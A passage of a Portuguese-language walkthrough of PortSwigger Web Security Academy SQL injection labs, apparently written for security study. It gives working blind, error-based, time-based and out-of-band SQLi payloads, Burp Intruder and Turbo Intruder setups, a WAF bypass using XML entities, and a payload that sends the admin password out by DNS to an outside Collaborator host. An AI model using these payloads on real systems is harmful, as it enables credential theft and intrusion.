→ "Welcome back" = usuário existe.

**Etapa 4 — Determinar o comprimento da senha:**

Teste progressivamente, incrementando o número:

```
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>5)='a
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>10)='a
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>20)='a
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>19)='a
```

Quando `>19` retorna "Welcome back" e `>20` não retorna, a senha tem **20 caracteres**.

**Etapa 5 — Extrair cada caractere da senha (via Burp Intruder):**

Configure o Intruder com o payload abaixo, usando dois pontos de ataque:
- Posição 1: índice do caractere (1 a 20)
- Posição 2: valor testado (a-z, 0-9)

```
TrackingId=xyz' AND (SELECT SUBSTRING(password,§1§,1) FROM users WHERE username='administrator')='§a§
```

**Configuração do Burp Intruder:**

- Tipo de ataque: **Cluster bomb**
- Payload set 1: números de 1 a 20 (posição do caractere)
- Payload set 2: caracteres `a-z` e `0-9`
- Grep — Match: `Welcome back`
- Filtre pelos resultados que contêm "Welcome back" → cada resultado revela o caractere na posição correspondente

**Etapa 6 — Montar a senha e fazer login:**

Após coletar todos os 20 caracteres, acesse `/login` e faça login com `administrator` e a senha descoberta.

**Explicação:**

- Esta técnica extrai informações binariamente: a cada teste, sabemos se um caractere específico corresponde ao valor real.
- Com 20 caracteres e ~36 possibilidades por posição, são necessárias no máximo 720 requisições (20 × 36).
- O Intruder do Burp Community Edition é lento (thread única); o Burp Professional ou o Turbo Intruder são mais eficientes.
- `SUBSTRING(string, posição, comprimento)` — em PostgreSQL/MySQL o índice começa em 1.

---

### Lab 12: Blind SQL injection with conditional errors — Practitioner {#lab-12}

**URL do lab:** https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors

**Objetivo:** Explorar blind SQL injection via erros condicionais em um banco Oracle para descobrir a senha do `administrator` e fazer login.

**Contexto:**

- Banco de dados: **Oracle**
- A aplicação não exibe diferenças de conteúdo baseadas no resultado da query
- Mas retorna HTTP 500 quando ocorre um erro SQL e HTTP 200 quando não ocorre
- A técnica: provocar um erro de divisão por zero (`1/0`) apenas quando a condição for verdadeira

**Etapa 1 — Confirmar injeção:**

```
TrackingId=xyz'
```
→ Erro SQL (HTTP 500)

```
TrackingId=xyz''
```
→ Sem erro (HTTP 200) — a query ficou sintaticamente válida com duas aspas

**Etapa 2 — Confirmar banco Oracle:**

```
TrackingId=xyz'||(SELECT '' FROM dual)||'
```
→ Sem erro = Oracle confirmado (a tabela `dual` existe apenas no Oracle)

```
TrackingId=xyz'||(SELECT '' FROM not-a-real-table)||'
```
→ Erro = processamento SQL confirmado (tabela inexistente gera erro)

**Etapa 3 — Testar erro condicional:**

```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```
→ HTTP 500 (1=1 é verdadeiro, divide por zero)

```
TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```
→ HTTP 200 (1=2 é falso, retorna string vazia sem erro)

**Etapa 4 — Confirmar existência do usuário `administrator`:**

```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```
→ HTTP 500 = usuário existe (a query retornou uma linha, o CASE avaliou para erro)

**Etapa 5 — Determinar comprimento da senha:**

```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Incremente o número até HTTP 200 aparecer:
- `LENGTH(password)>19` → HTTP 500 (verdadeiro)
- `LENGTH(password)>20` → HTTP 200 (falso)
- Conclusão: senha tem **20 caracteres**

**Etapa 6 — Extrair caracteres da senha via Burp Intruder:**

```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,§1§,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

**Configuração do Intruder:**

- Tipo de ataque: **Cluster bomb**
- Payload set 1: 1 a 20 (posição)
- Payload set 2: a-z, 0-9 (caracteres)
- Coluna de status: filtre por **HTTP 500** → identifica o caractere correto em cada posição

**Etapa 7 — Login:**

Monte a senha completa e faça login como `administrator`.

**Explicação:**

- Esta técnica usa erros de banco de dados (divisão por zero) como oráculo binário.
- `TO_CHAR(1/0)` no Oracle gera: `ORA-01476: divisor is equal to zero`
- O `CASE WHEN` avalia a condição e escolhe entre causar erro ou retornar string vazia.
- HTTP 500 = condição verdadeira; HTTP 200 = condição falsa.
- A vantagem sobre conditional responses é que funciona mesmo quando a aplicação não exibe diferenças visíveis no conteúdo.

---

### Lab 13: Visible error-based SQL injection — Practitioner {#lab-13}

**URL do lab:** https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based

**Objetivo:** Explorar mensagens de erro detalhadas do banco de dados para vazamento direto da senha do `administrator` através da função `CAST`.

**Contexto:**

- O banco retorna mensagens de erro detalhadas na resposta HTTP
- A técnica usa `CAST` para converter tipos incompatíveis e forçar o banco a exibir o valor na mensagem de erro
- O cookie `TrackingId` é vulnerável

**Etapa 1 — Confirmar vulnerabilidade:**

Adicione uma aspa simples ao cookie:

```
TrackingId=ogAZZfxtOKUELbuJ'
```

→ Erro SQL visível na resposta, algo como:
`Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = 'ogAZZfxtOKUELbuJ''. Expected char`

**Etapa 2 — Fechar a query com comentário:**

```
TrackingId=ogAZZfxtOKUELbuJ'--
```

→ Sem erro. A query está sintaticamente válida agora.

**Etapa 3 — Injetar CAST básico para confirmar execução:**

```
TrackingId=' AND CAST((SELECT 1) AS int)--
```

→ Pode retornar erro: `"AND condition must use a boolean operator"`

Corrija tornando uma comparação booleana:

```
TrackingId=' AND 1=CAST((SELECT 1) AS int)--
```

→ Sem erro. A expressão `1=CAST(1 AS int)` é válida.

**Etapa 4 — Extrair username da tabela users:**

```
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

→ Erro de conversão! A mensagem de erro vaza o valor:
`ERROR: invalid input syntax for type integer: "administrator"`

Agora sabemos que o primeiro usuário é `administrator`.

**Etapa 5 — Extrair a senha:**

```
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

→ Erro de conversão! A mensagem vaza a senha:
`ERROR: invalid input syntax for type integer: "s3cur3p@ssw0rd"`

**Nota sobre tamanho do cookie:**

Se a resposta mostrar erro de truncamento, o cookie pode estar cortando o payload. Limpe o valor original do TrackingId para dar espaço:

```
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```
(sem valor original antes da aspa)

**Etapa 6 — Login:**

Use a senha vazada para fazer login como `administrator` em `/login`.

**Explicação:**

- `CAST(valor AS tipo)` tenta converter o valor para o tipo especificado.
- Quando o valor é uma string (como `"administrator"`) e o tipo alvo é `int`, o banco gera um erro revelando o valor que tentou converter.
- O `LIMIT 1` é essencial: sem ele, se a subquery retornar múltiplas linhas, o banco gerará erro de "subquery returned more than one row" em vez do erro de conversão útil.
- Esta técnica é extremamente eficiente — extrai dados com apenas 1-2 requisições em vez das centenas necessárias para blind SQLi.

---

### Lab 14: Blind SQL injection with time delays — Practitioner {#lab-14}

**URL do lab:** https://portswigger.net/web-security/sql-injection/blind/lab-time-delays

**Objetivo:** Provar a existência de SQL injection em um banco de dados que não retorna resultados nem erros visíveis, usando um delay de 10 segundos como prova de exploração.

**Contexto:**

- A aplicação não muda em nada sua resposta (nem conteúdo nem status HTTP) com base na query
- A única forma de detectar SQLi é através de atrasos no tempo de resposta
- O banco usado neste lab é **PostgreSQL**

**Passos:**

1. Intercepte a requisição contendo o cookie `TrackingId`.
2. Envie para o Burp Repeater.
3. Modifique o `TrackingId` com o payload de time delay:

**Payload (PostgreSQL):**

```
TrackingId=x'||pg_sleep(10)--
```

4. Envie a requisição e observe que a resposta demora aproximadamente 10 segundos.
5. O lab está resolvido quando a aplicação responder com o delay.

**Por que `||` em vez de espaço?**

Em PostgreSQL, `||` é o operador de concatenação. Ao usar `x'||pg_sleep(10)--`, a query executa a função `pg_sleep(10)` como parte de uma concatenação de string (mesmo sem retornar valor útil, a função é executada).

**Payloads por banco de dados:**

```sql
-- Oracle
TrackingId=x'||dbms_pipe.receive_message(('a'),10)--

-- Microsoft SQL Server
TrackingId=x'; WAITFOR DELAY '0:0:10'--

-- PostgreSQL
TrackingId=x'||pg_sleep(10)--

-- MySQL
TrackingId=x'||SLEEP(10)--
```

**Explicação:**

- Time-based blind SQLi é a técnica mais lenta porém mais universalmente aplicável.
- Funciona mesmo quando não há diferença visível alguma na resposta (nem conteúdo, nem status HTTP, nem cookies).
- O delay é a única forma de confirmar execução da query.
- Em ambientes reais, o atacante testa cada banco com seu payload específico até encontrar qual atrasa a resposta.
- Para extração de dados, o delay é combinado com condições CASE WHEN (ver Lab 15).

---

### Lab 15: Blind SQL injection with time delays and information retrieval — Practitioner {#lab-15}

**URL do lab:** https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval

**Objetivo:** Usar time-based blind SQL injection para descobrir a senha do `administrator` e fazer login, inferindo cada caractere através de atrasos condicionais na resposta.

**Contexto:**

- Banco: **PostgreSQL**
- A aplicação não exibe nenhuma diferença visível na resposta
- Delay = condição verdadeira; sem delay = condição falsa

**Etapa 1 — Confirmar time-based SQLi:**

```
TrackingId=x';SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--
```
→ Resposta demora 10 segundos ✓

```
TrackingId=x';SELECT CASE WHEN (1=2) THEN pg_sleep(10) ELSE pg_sleep(0) END--
```
→ Resposta imediata ✓

**Etapa 2 — Confirmar usuário `administrator`:**

```
TrackingId=x';SELECT CASE WHEN (username='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```
→ Delay de 10 segundos = usuário existe.

**Etapa 3 — Determinar comprimento da senha:**

```
TrackingId=x';SELECT CASE WHEN (username='administrator' AND LENGTH(password)>1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

Teste progressivamente até encontrar o ponto de corte:
- `LENGTH(password)>19` → delay (verdadeiro)
- `LENGTH(password)>20` → sem delay (falso)
- Conclusão: senha tem **20 caracteres**

**Etapa 4 — Extrair senha via Burp Intruder (modo time-based):**

**Payload base:**

```
TrackingId=x';SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,§1§,1)='§a§') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

**Configuração do Intruder:**

- Tipo de ataque: **Cluster bomb**
- Payload set 1: 1 a 20
- Payload set 2: a-z, 0-9
- Em "Settings" → Resource pool: defina 1 thread (para não misturar os tempos)
- Em "Settings" → Grep — Extract: não se aplica aqui
- Analise a coluna "Response received" (tempo em ms): respostas com ~10000ms = match

**Usando Turbo Intruder (mais eficiente):**

O Turbo Intruder (extensão do Burp) é recomendado para este lab pois:
- Suporta múltiplas threads com controle preciso
- Permite medir tempo de resposta programaticamente
- É muito mais rápido que o Intruder padrão na versão Community

**Script exemplo para Turbo Intruder:**

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=1,
                          requestsPerConnection=100,
                          pipeline=False)
    for i in range(1, 21):
        for c in 'abcdefghijklmnopqrstuvwxyz0123456789':
            engine.queue(target.req, [str(i), c])

def handleResponse(req, interesting):
    if req.time > 9:
        table.add(req)
```

**Etapa 5 — Login:**

Monte a senha completa e faça login como `administrator`.

**Explicação:**

- Esta técnica é a mais trabalhosa: extrai 1 bit de informação por requisição (delay ou não).
- Para 20 caracteres com 36 possibilidades, são até 720 requisições, cada uma podendo demorar 10 segundos no pior caso.
- O delay de 10 segundos é suficientemente longo para distinguir de latência normal de rede (~1-2 segundos).
- Em ambientes reais, delays menores (2-3 segundos) são preferíveis para reduzir o tempo total de ataque.

---

### Lab 16: Blind SQL injection with out-of-band interaction — Expert {#lab-16}

**URL do lab:** https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band

**Objetivo:** Explorar blind SQL injection para forçar o servidor a realizar uma consulta DNS para um servidor controlado (Burp Collaborator), provando a execução de queries assíncronas.

**Contexto:**

- O banco é **Oracle**
- A query SQL é executada **assincronamente** — não afeta a resposta HTTP de forma alguma
- Nenhuma das técnicas anteriores (conditional responses, errors, time delays) funciona
- A única forma de detectar é via interações de rede out-of-band (OOB)
- Requer Burp Suite **Professional** (para acesso ao Burp Collaborator)

**Conceito — Out-of-Band (OAST):**

O atacante injeta um payload que faz o servidor de banco de dados realizar uma requisição DNS ou HTTP para um servidor controlado pelo atacante. O servidor Burp Collaborator registra essas interações.

**Passos:**

1. Abra o Burp Suite Professional e acesse a aba **Collaborator**.
2. Clique em "Copy to clipboard" para copiar o subdomínio do Collaborator (ex: `0efdymgw1o5w9inae8mg4dfrgim9ay.oastify.com`).
3. Intercepte a requisição contendo o cookie `TrackingId`.
4. Envie para o Repeater.
5. Substitua o valor do `TrackingId` pelo payload abaixo, inserindo o subdomínio do Collaborator:

**Payload Oracle (via XXE / EXTRACTVALUE):**

```
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//SEU-COLABORADOR.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
```

**Versão decodificada (mais legível):**

```sql
x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://SEU-COLABORADOR.oastify.com/"> %remote;]>'),'/l') FROM dual--
```

**Payload alternativo (Oracle com UTL_INADDR — requer privilégios elevados):**

```sql
x' UNION SELECT UTL_INADDR.get_host_address('SEU-COLABORADOR.oastify.com') FROM dual--
```

6. No Repeater, clique com o botão direito no payload e selecione **"Insert Collaborator payload"** para inserir o subdomínio automaticamente.
7. Envie a requisição.
8. Na aba Collaborator, clique em **"Poll now"**.
9. Observe que uma interação DNS foi registrada para o seu subdomínio.
10. O lab está resolvido.

**Payloads OOB por banco de dados:**

```sql
-- Oracle (XXE)
UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://COLABORADOR/"> %remote;]>'),'/l') FROM dual

-- Microsoft SQL Server
'; exec master..xp_dirtree '//COLABORADOR/a'--

-- PostgreSQL
'; copy (SELECT '') to program 'nslookup COLABORADOR'--

-- MySQL (apenas Windows)
LOAD_FILE('\\\\COLABORADOR\\a')
```

**Explicação:**

- Técnicas OOB são necessárias quando a aplicação processa queries completamente fora do ciclo de resposta HTTP.
- O Oracle `EXTRACTVALUE` com XMLType explora o processamento XML para forçar requisições HTTP/DNS externas.
- O Burp Collaborator é um servidor público controlado pela PortSwigger que registra interações DNS, HTTP e SMTP.
- Esta é classificada como nível **Expert** porque requer Burp Professional e entendimento avançado de XXE e processamento XML do Oracle.
- Variante avançada (exfiltração de dados): ver Lab 16b — Blind SQL injection with out-of-band data exfiltration.

**Payload de exfiltração de dados (variante avançada):**

```sql
x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.COLABORADOR/"> %remote;]>'),'/l') FROM dual--
```

A senha aparece como subdomínio na interação DNS registrada no Collaborator.

---

### Lab 17: SQL injection with filter bypass via XML encoding — Practitioner {#lab-17}

**URL do lab:** https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding

**Objetivo:** Contornar um WAF (Web Application Firewall) que bloqueia payloads SQL comuns, usando codificação XML para ofuscar a injeção e extrair credenciais do `administrator`.

**Contexto:**

- A funcionalidade "Check stock" envia `productId` e `storeId` em formato XML via POST
- Um WAF bloqueia requisições com palavras-chave SQL como `UNION`, `SELECT`, etc.
- A técnica: codificar os caracteres do payload em entidades XML decimais ou hexadecimais
- O servidor decodifica as entidades antes de processar o SQL, contornando o WAF
- Requer a extensão **Hackvertor** do Burp Suite

**Passos:**

**Etapa 1 — Identificar o endpoint vulnerável:**

Clique em "Check stock" em qualquer produto e intercepte a requisição no Burp. A requisição será:

```http
POST /product/stock HTTP/1.1
...

<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

Envie para o Repeater.

**Etapa 2 — Confirmar que a entrada é avaliada:**

Modifique o `storeId` com uma expressão matemática:

```xml
<storeId>1+1</storeId>
```

→ Se retornar o estoque da loja 2, confirma que a expressão é avaliada.

**Etapa 3 — Tentar UNION diretamente (será bloqueado):**

```xml
<storeId>1 UNION SELECT NULL</storeId>
```

→ Resposta: `"Attack detected"` ou HTTP 403 (WAF bloqueou)

**Etapa 4 — Instalar e usar o Hackvertor:**

1. No Burp, vá em **Extensions** → **BApp Store** → Instale **Hackvertor**.
2. No Repeater, selecione o payload SQL (ex: `1 UNION SELECT NULL`).
3. Clique com o botão direito → **Extensions** → **Hackvertor** → **Encode** → **dec_entities** (ou **hex_entities**).
4. O Hackvertor envolverá o texto com tags de codificação:

```xml
<storeId><@dec_entities>1 UNION SELECT NULL</@dec_entities></storeId>
```

O payload codificado em decimal ficará assim:
```
1 &#85;&#78;&#73;&#79;&#78; &#83;&#69;&#76;&#69;&#67;&#84; &#78;&#85;&#76;&#76;
```

**Etapa 5 — Determinar número de colunas:**

```xml
<storeId><@dec_entities>1 UNION SELECT NULL</@dec_entities></storeId>
```

→ Se retornar 0 unidades (sem erro), há 1 coluna.

```xml
<storeId><@dec_entities>1 UNION SELECT NULL,NULL</@dec_entities></storeId>
```

→ Erro = confirma que há apenas 1 coluna.

**Etapa 6 — Extrair credenciais concatenadas na única coluna:**

Como só há 1 coluna disponível, concatene username e senha:

```xml
<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities></storeId>
```

**Como funciona a codificação:**

| Caractere | Decimal | Hexadecimal |
|---|---|---|
| `U` | `&#85;` | `&#x55;` |
| `N` | `&#78;` | `&#x4e;` |
| `I` | `&#73;` | `&#x49;` |
| `O` | `&#79;` | `&#x4f;` |

O WAF vê entidades XML inofensivas. O parser XML do servidor decodifica para SQL puro antes da execução.

**Etapa 7 — Obter as credenciais:**

A resposta exibirá algo como:
```
administrator~s3cur3p@ssw0rd
wiener~peter
carlos~montoya
```

**Etapa 8 — Login:**

Use `administrator` e a senha extraída para fazer login em `/login`.

**Sem Hackvertor (codificação manual):**

Você pode codificar manualmente usando uma tabela ASCII. Por exemplo, `UNION` em decimal:
```
&#85;&#78;&#73;&#79;&#78;
```

Ou via Burp Decoder: cole o texto → Encode as → HTML.

**Explicação:**

- WAFs comumente analisam o payload em texto simples, buscando palavras-chave como `UNION`, `SELECT`, `FROM`.
- A codificação XML converte cada caractere em sua representação de entidade XML numérica, tornando o payload irreconhecível para o WAF.
- O servidor descodifica as entidades XML antes de passar o valor para o SQL, portanto o banco recebe o payload original e o executa normalmente.
- Esta técnica demonstra que WAFs por si só não são suficientes — a sanitização deve ocorrer após a decodificação, no nível da aplicação.
- A extensão Hackvertor automatiza a codificação e decodificação, tornando o processo muito mais ágil.

---

## Referências e Recursos

- PortSwigger Web Security Academy — SQL Injection: https://portswigger.net/web-security/sql-injection
- PortSwigger SQL Injection Cheat Sheet: https://portswigger.net/web-security/sql-injection/cheat-sheet
- UNION Attacks: https://portswigger.net/web-security/sql-injection/union-attacks
- Blind SQL Injection: https://portswigger.net/web-security/sql-injection/blind
- Examining the Database: https://portswigger.net/web-security/sql-injection/examining-the-database
- OWASP SQL Injection: https://owasp.org/www-community/attacks/SQL_Injection

---

*Documento criado para fins de pesquisa de segurança e estudo. Todo conteúdo baseado nos materiais públicos da PortSwigger Web Security Academy.*
